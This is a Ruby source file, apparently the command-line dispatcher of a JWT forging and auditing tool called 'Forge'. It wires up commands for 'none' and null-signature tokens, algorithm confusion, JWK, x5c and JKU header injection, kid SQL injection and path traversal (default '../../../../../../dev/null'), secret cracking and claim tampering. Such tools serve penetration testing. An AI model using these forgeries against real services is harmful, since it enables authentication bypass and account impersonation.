require "json"
require_relative "version"
require_relative "banner"
require_relative "token"
require_relative "signer"
require_relative "attack"
require_relative "crack"
require_relative "report"

module Forge
  module CLI
    COMMANDS = %w[analyze decode none nullsig confusion jwk jku x5c kid crack tamper sign].freeze

    module_function

    def run(argv)
      options, positional = parse(argv)
      if options[:version]
        puts VERSION
        return 0
      end

      command = COMMANDS.include?(positional.first) ? positional.shift : "analyze"
      color = $stdout.tty? && !options[:nocolor]
      warn Banner.render($stderr.tty? && !options[:nocolor]) unless options[:quiet]

      case command
      when "analyze", "decode" then analyze(positional, options, color)
      when "none" then none(positional, options)
      when "nullsig" then nullsig(positional)
      when "confusion" then confusion(positional, options)
      when "jwk" then jwk(positional, options)
      when "x5c" then x5c(positional, options)
      when "jku" then jku(positional, options)
      when "kid" then kid(positional, options)
      when "crack" then crack(positional, options, color)
      when "tamper" then tamper(positional, options)
      when "sign" then sign(options)
      else
        warn "unknown command: #{command}"
        1
      end
    rescue StandardError => error
      warn "error: #{error.message}"
      1
    end

    def analyze(positional, options, color)
      token = Token.parse(require_token(positional))
      findings = Attack.audit(token)
      if options[:json]
        Report.json({ "header" => token.header, "payload" => token.payload,
                      "algorithm" => token.algorithm, "findings" => findings }, $stdout)
      else
        Report.decode(token, findings, color, $stdout)
      end
      0
    end

    def none(positional, options)
      token = Token.parse(require_token(positional))
      variants = Attack.none_variants(token)
      if options[:json]
        Report.json(variants, $stdout)
      else
        variants.each { |variant| puts "#{variant["alg"]}/#{variant["variant"]}\t#{variant["token"]}" }
      end
      0
    end

    def nullsig(positional)
      token = Token.parse(require_token(positional))
      puts Attack.null_signature(token)
      0
    end

    def confusion(positional, options)
      token = Token.parse(require_token(positional))
      raise ArgumentError, "confusion needs -pub <public-key.pem>" unless options[:public]

      pem = File.read(options[:public])
      algorithm = options[:algorithm] || "HS256"
      variants = Attack.confusion_variants(token, pem, algorithm)
      if options[:json]
        Report.json(variants, $stdout)
      else
        variants.each { |variant| puts "#{variant["form"]}\t#{variant["token"]}" }
      end
      0
    end

    def jwk(positional, options)
      token = Token.parse(require_token(positional))
      result = Attack.jwk_injection(token, payload(token, options))
      emit_forgery(result, options)
      0
    end

    def x5c(positional, options)
      token = Token.parse(require_token(positional))
      emit_forgery(Attack.x5c_injection(token, payload(token, options)), options)
      0
    end

    def jku(positional, options)
      token = Token.parse(require_token(positional))
      raise ArgumentError, "jku needs -jku <url>" unless options[:jku]

      result = Attack.jku_injection(token, options[:jku], payload(token, options))
      if options[:json]
        Report.json(result, $stdout)
      else
        puts result["token"]
        warn "host this JWKS at #{options[:jku]}:"
        warn result["jwks"]
      end
      0
    end

    def kid(positional, options)
      token = Token.parse(require_token(positional))
      forged =
        if options[:sqli]
          Attack.kid_injection(token, options[:sqli], options[:secret] || "", payload(token, options))
        else
          Attack.kid_file(token, options[:file] || "../../../../../../dev/null", options[:secret] || "", payload(token, options))
        end
      puts forged
      0
    end

    def crack(positional, options, color)
      token = Token.parse(require_token(positional))
      candidates = options[:wordlist] ? Crack.from_file(options[:wordlist]) : Crack.common
      secret = Crack.run(token, candidates)
      if secret
        Report.emit(options[:json] ? JSON.generate("secret" => secret) : "#{Report.tag("critical", "CRACKED", color)} secret is #{secret.inspect}", $stdout)
        0
      else
        Report.emit("secret not found", $stdout)
        1
      end
    end

    def tamper(positional, options)
      token = Token.parse(require_token(positional))
      forged = Attack.tamper(token, options[:set], secret: options[:secret],
                                                   algorithm: options[:algorithm], none: options[:none])
      puts forged
      0
    end

    def sign(options)
      raise ArgumentError, "sign needs -secret <value>" unless options[:secret]

      algorithm = options[:algorithm] || "HS256"
      puts Attack.sign(options[:set], options[:secret], algorithm)
      0
    end

    def payload(token, options)
      base = token.payload.is_a?(Hash) ? token.payload : {}
      base.merge(options[:set])
    end

    def emit_forgery(result, options)
      if options[:json]
        Report.json(result, $stdout)
      else
        puts result["token"]
      end
    end

    def require_token(positional)
      token = positional.shift || ($stdin.tty? ? nil : $stdin.read.strip)
      raise ArgumentError, "a token is required" if token.nil? || token.empty?

      token
    end

    def parse(argv)
      options = { set: {} }
      positional = []
      index = 0
      while index < argv.length
        argument = argv[index]
        case argument
        when "-json" then options[:json] = true
        when "-nc" then options[:nocolor] = true
        when "-q" then options[:quiet] = true
        when "-none" then options[:none] = true
        when "-version", "--version" then options[:version] = true
        when "-w", "-wordlist" then index += 1; options[:wordlist] = argv[index]
        when "-pub", "-public" then index += 1; options[:public] = argv[index]
        when "-secret" then index += 1; options[:secret] = argv[index]
        when "-alg" then index += 1; options[:algorithm] = argv[index]
        when "-jku" then index += 1; options[:jku] = argv[index]
        when "-file" then index += 1; options[:file] = argv[index]
        when "-sqli" then index += 1; options[:sqli] = argv[index]
        when "-set", "-claim"
          index += 1
          key, value = split_pair(argv[index])
          options[:set][key] = value
        else
          positional << argument
        end
        index += 1
      end
      [options, positional]
    end

    def split_pair(pair)
      key, _, value = pair.to_s.partition("=")
      parsed = begin
        JSON.parse(value)
      rescue JSON::ParserError
        value
      end
      [key, parsed]
    end
  end
end
